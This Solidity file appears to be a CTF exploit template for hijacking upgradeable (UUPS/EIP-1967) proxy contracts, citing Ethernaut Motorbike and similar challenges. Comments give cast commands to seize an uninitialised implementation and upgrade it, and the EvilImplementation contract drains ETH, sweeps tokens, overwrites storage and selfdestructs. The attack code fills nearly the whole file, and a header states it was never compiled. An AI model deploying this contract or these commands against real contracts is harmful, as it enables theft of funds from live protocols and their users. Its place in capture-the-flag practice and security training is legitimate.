// SPDX-License-Identifier: MIT
// Upgradeable-contract takeover: initialise what nobody initialised, then upgrade to your own implementation (Ethernaut Motorbike, HTB Stargazer, DVDF Climber).
// NOT compiled on the machine that wrote it (no solc there): run `forge build` once before a CTF.
pragma solidity ^0.8.20;

// 1. implementation address:  cast storage $PROXY 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc
// 2. cast send $IMPL 'initialize()'                       (if it was never initialised: you become its owner/upgrader)
// 3. deploy Evil below, then
//    cast send $IMPL_OR_PROXY 'upgradeToAndCall(address,bytes)' <evil> $(cast calldata 'pwn(address)' $ME)
contract EvilImplementation {
    // UUPS proxies (OpenZeppelin) check that the new implementation reports the EIP-1967 slot
    function proxiableUUID() external pure returns (bytes32) {
        return 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc;
    }

    // runs via delegatecall = on the PROXY's storage and balance
    function pwn(address payable to) external {
        (bool ok,) = to.call{value: address(this).balance}("");
        require(ok, "payout failed");
    }

    function writeSlot(bytes32 slot, bytes32 value) external {
        assembly {
            sstore(slot, value)
        }
    }

    function sweepToken(address token, address to) external {
        (, bytes memory bal) = token.staticcall(abi.encodeWithSignature("balanceOf(address)", address(this)));
        (bool ok,) = token.call(abi.encodeWithSignature("transfer(address,uint256)", to, abi.decode(bal, (uint256))));
        require(ok, "sweep failed");
    }

    // Motorbike before Cancun: destroy the implementation so the proxy points at nothing
    function kill() external {
        selfdestruct(payable(tx.origin));
    }
}
